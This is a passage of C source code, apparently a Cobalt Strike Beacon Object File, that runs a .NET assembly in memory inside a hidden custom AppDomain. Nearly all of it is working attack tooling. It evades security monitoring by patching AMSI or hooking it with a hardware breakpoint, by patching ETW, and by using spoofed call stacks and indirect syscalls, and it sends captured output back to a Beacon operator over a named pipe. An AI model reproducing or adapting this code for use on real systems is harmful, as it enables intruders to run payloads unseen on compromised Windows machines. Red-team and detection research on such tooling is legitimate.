    DRAUGR_API(pVariantInit, &vtEmpty);
    VARIANT vtRet;
    DRAUGR_API(pVariantInit, &vtRet);

    SAFEARRAYBOUND sabParams = { 1, 0 };
    SAFEARRAY* saParams = DRAUGR_API(pSafeArrayCreate, VT_VARIANT, 1, &sabParams);

    if (lpwAssemblyArgs != NULL && wcslen(lpwAssemblyArgs) > 0) {
        DWORD dwArgCount = 1;
        LPWSTR lpwTempArgs = lpwAssemblyArgs;
        while (*lpwTempArgs) {
            if (*lpwTempArgs == L' ') dwArgCount++;
            lpwTempArgs++;
        }

        SAFEARRAYBOUND sabArgs = { dwArgCount, 0 };
        SAFEARRAY* saArgs = DRAUGR_API(pSafeArrayCreate, VT_BSTR, 1, &sabArgs);

        if (saArgs) {
            LPWSTR lpwArgsCopy = _wcsdup(lpwAssemblyArgs);
            LPWSTR lpwContext = NULL;
            LPWSTR lpwToken = wcstok_s(lpwArgsCopy, L" ", &lpwContext);
            LONG lIndex = 0;

            while (lpwToken != NULL && lIndex < (LONG)dwArgCount) {
                BSTR bstrArg = DRAUGR_API(pSysAllocString, lpwToken);
                DRAUGR_API(pSafeArrayPutElement, saArgs, &lIndex, bstrArg);
                DRAUGR_API(pSysFreeString, bstrArg);
                lIndex++;
                lpwToken = wcstok_s(NULL, L" ", &lpwContext);
            }

            free(lpwArgsCopy);

            VARIANT vtArgs;
            DRAUGR_API(pVariantInit, &vtArgs);
            vtArgs.vt = VT_ARRAY | VT_BSTR;
            vtArgs.parray = saArgs;

            LONG lParamIndex = 0;
            DRAUGR_API(pSafeArrayPutElement, saParams, &lParamIndex, &vtArgs);

            hRes = pMethodInfo->lpVtbl->Invoke_3(pMethodInfo, vtEmpty, saParams, &vtRet);

            DRAUGR_API(pVariantClear, &vtArgs);
        }
        else {
            hRes = pMethodInfo->lpVtbl->Invoke_3(pMethodInfo, vtEmpty, saParams, &vtRet);
        }
    }
    else {
        hRes = pMethodInfo->lpVtbl->Invoke_3(pMethodInfo, vtEmpty, saParams, &vtRet);
    }

    DRAUGR_API(pSafeArrayDestroy, saParams);
    DRAUGR_API(pVariantClear, &vtRet);

    //BeaconPrintf(CALLBACK_OUTPUT, "Assembly executed, result: 0x%llx\n", hRes);

    if (pMethodInfo) {
        pMethodInfo->lpVtbl->Release(pMethodInfo);
        pMethodInfo = NULL;
    }

    if (pAssembly) {
        pAssembly->lpVtbl->Release(pAssembly);
        pAssembly = NULL;
    }

    if (pSafeArray) {
        DRAUGR_API(pSafeArrayDestroy, pSafeArray);
        pSafeArray = NULL;
    }

    if (pCustomAppDomain) {
        pCustomAppDomain->lpVtbl->Release(pCustomAppDomain);
        pCustomAppDomain = NULL;
    }

    //BeaconPrintf(CALLBACK_OUTPUT, "Unloading AppDomain: %ws\n", lpwDomainName);

    if (pCustomAppDomainThunk) {
        hRes = pRuntimeHost->lpVtbl->UnloadDomain(pRuntimeHost, pCustomAppDomainThunk);
        if (FAILED(hRes)) {
            BeaconPrintf(CALLBACK_OUTPUT, "Failed to unload AppDomain ! Error : %llx\n", hRes);

        }
        /*
        else {
            BeaconPrintf(CALLBACK_OUTPUT, "UnloadDomain returned successfully\n");
        }
        */

        pCustomAppDomainThunk->lpVtbl->Release(pCustomAppDomainThunk);
        pCustomAppDomainThunk = NULL;
    }

    if (pAppDomain) {
        pAppDomain->lpVtbl->Release(pAppDomain);
        pAppDomain = NULL;
    }

    if (pAppDomainThunk) {
        pAppDomainThunk->lpVtbl->Release(pAppDomainThunk);
        pAppDomainThunk = NULL;
    }

    if (pRuntimeHost) {
        pRuntimeHost->lpVtbl->Release(pRuntimeHost);
        pRuntimeHost = NULL;
    }

    if (pRuntimeInfo) {
        pRuntimeInfo->lpVtbl->Release(pRuntimeInfo);
        pRuntimeInfo = NULL;
    }

    if (pRuntimeEnum) {
        pRuntimeEnum->lpVtbl->Release(pRuntimeEnum);
        pRuntimeEnum = NULL;
    }

    if (pMetaHost) {
        pMetaHost->lpVtbl->Release(pMetaHost);
        pMetaHost = NULL;
    }

    if (pMscoree) {
        DRAUGR_API(pFreeLibrary, pMscoree);
        pMscoree = NULL;
    }

    return hRes;
}

/**
 * @brief Main entry point for the Beacon Object File
 * 
 * Parses configuration, loads required libraries, applies AMSI/ETW evasion,
 * creates a named pipe for output capture, executes the .NET assembly in a
 * custom AppDomain, captures output, and cleans up resources.
 * 
 * @param args Packed argument data from Beacon
 * @param alen Length of packed arguments
 */
void go(char *args, int alen) {

    CONFIG  Config = { 0 };
    datap   parser;
    char*   assemblyArgs = NULL;           
    int     assemblyArgsLen = 0;
    char*   assemblyData = NULL;
    int     assemblyDataSize = 0;
    LPWSTR  pipeName = NULL;               
    int     pipeNameSize = 0;
    LPWSTR  appDomainName = NULL;          
    int     appDomainNameSize = 0;
    
    BeaconDataParse(&parser, args, alen);

    Config.ProxyMethod = (PROXY_METHOD)BeaconDataInt(&parser);				
    Config.AmsiEvasion = (AMSI_EVASION_METHOD)BeaconDataInt(&parser);		
    Config.EtwEvasion = (ETW_EVASION_METHOD)BeaconDataInt(&parser);			
    
    pipeName = (LPWSTR)BeaconDataExtract(&parser, &pipeNameSize);			
    appDomainName = (LPWSTR)BeaconDataExtract(&parser, &appDomainNameSize);		

    _memcpy(&Config.PipeName, &wPipeNameBegin, PIPENAME_BEGIN_SIZE);
    _memcpy(
        (PBYTE)(C_DW64(&Config.PipeName) + (PIPENAME_BEGIN_SIZE - sizeof(WCHAR))),
        pipeName,
        pipeNameSize
    );

    _memcpy(&Config.AppDomainName, appDomainName, appDomainNameSize);

/*
    BeaconPrintf(CALLBACK_OUTPUT, "Pipename : %ws", Config.PipeName);
    BeaconPrintf(CALLBACK_OUTPUT, "Appdomain Name : %ws", Config.AppDomainName);
*/
    assemblyData = BeaconDataExtract(&parser, &assemblyDataSize);			
    if (assemblyData == NULL || assemblyDataSize == 0) {
        BeaconPrintf(CALLBACK_ERROR, "[!] No assembly data provided!");
        return;
    }

    //BeaconPrintf(CALLBACK_OUTPUT, "Assembly size : %d", assemblyDataSize);
    assemblyArgs = BeaconDataExtract(&parser, &assemblyArgsLen);
    
    /*
    BeaconPrintf(CALLBACK_OUTPUT, "    Arguments %ws", assemblyArgs);
    BeaconPrintf(CALLBACK_OUTPUT, "    Arguments length: %d", assemblyArgsLen);
   */
    
	if (!InitVxTable(&VxTable)) {
		BeaconPrintf(CALLBACK_ERROR, "Error during InitVxTable !");
		return;
	}

	if (!DraugrInit(&SyntheticStackframe)) {
		BeaconPrintf(CALLBACK_ERROR, "Error during DraugrInit !");
		return;
	}

	HMODULE	pOle32		= NULL;
	HMODULE	pMscoree	= NULL;
	HMODULE	pAmsi		= NULL;
	HMODULE pUser32		= NULL;
	HMODULE pKernel32	= GetModuleHandleA("Kernel32.dll");

	HANDLE	VehHandler = NULL;

	if(!LoadNeededLibrary(Config.ProxyMethod, &pAmsi, &pOle32, &pMscoree, &pUser32)) {
		BeaconPrintf(CALLBACK_ERROR, "Can't load needed librairies !!");
		return;
	}

	//BeaconPrintf(CALLBACK_OUTPUT, "Librairies load with success !");

	PVOID pAddVectoredExceptionHandler = GetProcAddress(pKernel32, "AddVectoredExceptionHandler");
	if(!pAddVectoredExceptionHandler) {
		BeaconPrintf(CALLBACK_ERROR, "Can't resolve KERNEL32!AddVectoredExceptionHandler !");
		return;
	}

	switch (Config.AmsiEvasion) {
		case (AMSI_HWBP):
		{
			VehHandler = DRAUGR_API(pAddVectoredExceptionHandler, 0, &ExceptionHandler);
			//BeaconPrintf(CALLBACK_OUTPUT, "VEH Handle :%p", VehHandler);
			if(VehHandler  == NULL) {
				BeaconPrintf(CALLBACK_ERROR, "Can't add VEH !");
			}
            /*
			else {
				BeaconPrintf(CALLBACK_OUTPUT, "Veh add with success !");
			}
			*/
			PVOID pAmsiScanBuffer = GetProcAddress(pAmsi, "AmsiScanBuffer");
			if (NT_ERROR(PutHwbp(pAmsiScanBuffer))) {
				BeaconPrintf(CALLBACK_ERROR, "Can't put HWBP !");
				return;
			}
			break;
		}

		case(AMSI_PATCH):
		{
			if (!AmsiPatch(pAmsi)) {
				BeaconPrintf(CALLBACK_ERROR, "Can't patch AMSI!AmsiScanBuffer !");
				return;
			}
			break;
		}
		default:
		{
			break;
		}
	}

    if (Config.EtwEvasion == ETW_PATCH_NTDLL) {
        if (!PatchEtw()) {
            BeaconPrintf(CALLBACK_ERROR, "Can't patch ETW !\n");
            return;
        }
    }


	PVOID	pGetConsoleWindow   = GetProcAddress(pKernel32, "GetConsoleWindow");
	PVOID	pAllocConsole       = GetProcAddress(pKernel32, "AllocConsole");
	PVOID	pFreeConsole        = GetProcAddress(pKernel32, "FreeConsole");
    PVOID   pCreateNamedPipeW   = GetProcAddress(pKernel32, "CreateNamedPipeW");
    PVOID   pCreateFileW        = GetProcAddress(pKernel32, "CreateFileW");
    PVOID   pReadFile           = GetProcAddress(pKernel32, "ReadFile");

	PVOID	pShowWindow	        = GetProcAddress(pUser32, "ShowWindow");

	if(!pGetConsoleWindow   || 
        !pAllocConsole      || 
        !pShowWindow        || 
        !pCreateNamedPipeW  || 
        !pCreateFileW       || 
        !pReadFile          || 
        !pFreeConsole)
    {
		BeaconPrintf(CALLBACK_ERROR, "Can't resolve function !");
		return;
	}

	PBYTE   pAssemblyStdOut         = NULL;
	HWND    hConsole                = NULL;

	HANDLE  hCurrentStdOut = NULL;
	HANDLE  hCurrentStdErr = NULL;
	HANDLE 	hFile = NULL;
	HANDLE 	hPipe = NULL;

    NTSTATUS    Status = 0;

	PPEB pPeb = __readgsqword(0x60);

	HRESULT hRes = 0;
	do 
	{
        // Create pipe and take file handle on it
        hPipe = DRAUGR_API(pCreateNamedPipeW, Config.PipeName, PIPE_ACCESS_DUPLEX | FILE_FLAG_FIRST_PIPE_INSTANCE, PIPE_TYPE_MESSAGE, PIPE_UNLIMITED_INSTANCES, PIPE_SIZE, PIPE_SIZE, 0, NULL);
        if(hPipe == INVALID_HANDLE_VALUE) {
            BeaconPrintf(CALLBACK_ERROR, "Can't create named pipe for %ws ! ERROR : %d", Config.PipeName, GetLastError());
            break;
        }

        hFile = DRAUGR_API(pCreateFileW, Config.PipeName, GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
		if(hFile == INVALID_HANDLE_VALUE) {
			BeaconPrintf(CALLBACK_ERROR, "Can't create file on pipe ! Error : %d Pipe : %llx", GetLastError(), hPipe);
			break;
		}

        // Create console and hide it
		hConsole = DRAUGR_API(pGetConsoleWindow, NULL);
		if (!hConsole) {
			DRAUGR_API(pAllocConsole, NULL);
			hConsole = DRAUGR_API(pGetConsoleWindow, NULL);
		}
		DRAUGR_API(pShowWindow, hConsole, SW_HIDE);


        // Backup and change stdout / stderr
		hCurrentStdOut = pPeb->ProcessParameters->StandardOutput;
		hCurrentStdErr = pPeb->ProcessParameters->StandardError;

		pPeb->ProcessParameters->StandardOutput = hFile;
		pPeb->ProcessParameters->StandardError = hFile;

        // Run the .net app
		hRes = ExecuteAssembly(assemblyData, assemblyDataSize, assemblyArgs, &Config.AppDomainName, pOle32, pMscoree, pAmsi);
		if (hRes != S_OK) {
			BeaconPrintf(CALLBACK_ERROR, "Erreur during the execution of assembly ! Error : %llx\n", hRes);
			break;
		}

        // Restore original stdout / stderr
		pPeb->ProcessParameters->StandardOutput = hCurrentStdOut;
        pPeb->ProcessParameters->StandardError  = hCurrentStdErr;

        // Allocate memory to receive output
		pAssemblyStdOut = malloc(PIPE_SIZE);
		if (!pAssemblyStdOut) {
			break;
		}
		_memset(pAssemblyStdOut, 0, PIPE_SIZE);

        // Read the pipe output and print it to console operator
        if(!DRAUGR_API(pReadFile, hPipe, pAssemblyStdOut, PIPE_SIZE, NULL, NULL)) {
            BeaconPrintf(CALLBACK_OUTPUT, "ReadFile error : %d", GetLastError());
        }
		BeaconPrintf(CALLBACK_OUTPUT, "%s", pAssemblyStdOut);

	} while(FALSE);

    if(pAssemblyStdOut) {
        free(pAssemblyStdOut);
    }

    if(hFile) {
		Status = DRAUGR_SYSCALL(NtClose, hFile);
        if(NT_ERROR(Status)) {
            BeaconPrintf(CALLBACK_ERROR, "Can't close handle ! Status : 0x%llx", Status);
        }
	}

	if(hPipe) {
		Status = DRAUGR_SYSCALL(NtClose, hPipe);
        if(NT_ERROR(Status)) {
            BeaconPrintf(CALLBACK_ERROR, "Can't close handle ! Status : 0x%llx", Status);
        }
	}


	if(Config.AmsiEvasion == AMSI_PATCH) {
		if(!RestoreAmsi(pAmsi)) {
			BeaconPrintf(CALLBACK_ERROR, "Can't restore original content of AMSI!AmsiScanBuffer !");
		}
        /*
		else{
			BeaconPrintf(CALLBACK_OUTPUT, "Amsi restore with success !");
		}
        */
	}

	if(Config.AmsiEvasion == AMSI_HWBP) {
		if(NT_ERROR(RemoveHwbp())) {
			BeaconPrintf(CALLBACK_ERROR, "Can't remove HWBP !");

		}

		PVOID pRemoveVectoredExceptionHandler = GetProcAddress(pKernel32, "RemoveVectoredExceptionHandler");
        if(!pRemoveVectoredExceptionHandler) {
            BeaconPrintf(CALLBACK_ERROR, "Can't resolve RemoveVectoredExceptionHandler !");
        } 
        if(DRAUGR_API(pRemoveVectoredExceptionHandler, VehHandler) == 0) {
            BeaconPrintf(CALLBACK_ERROR, "Can't remove VEH Handler ! Error : %d", GetLastError());
        }
	}

	if(Config.AmsiEvasion == AMSI_PATCH) {
		if(!RestoreAmsi(pAmsi)) {
			BeaconPrintf(CALLBACK_ERROR, "Can't restore original content of NTDLL!NtTraceEvent !");
		}
        /*
		else {
			BeaconPrintf(CALLBACK_OUTPUT, "ETW restore with success !");
		}
        */
	}

	pPeb->ProcessParameters->StandardOutput = hCurrentStdOut;
	pPeb->ProcessParameters->StandardError = hCurrentStdErr;

	DRAUGR_API(pFreeConsole, NULL);

}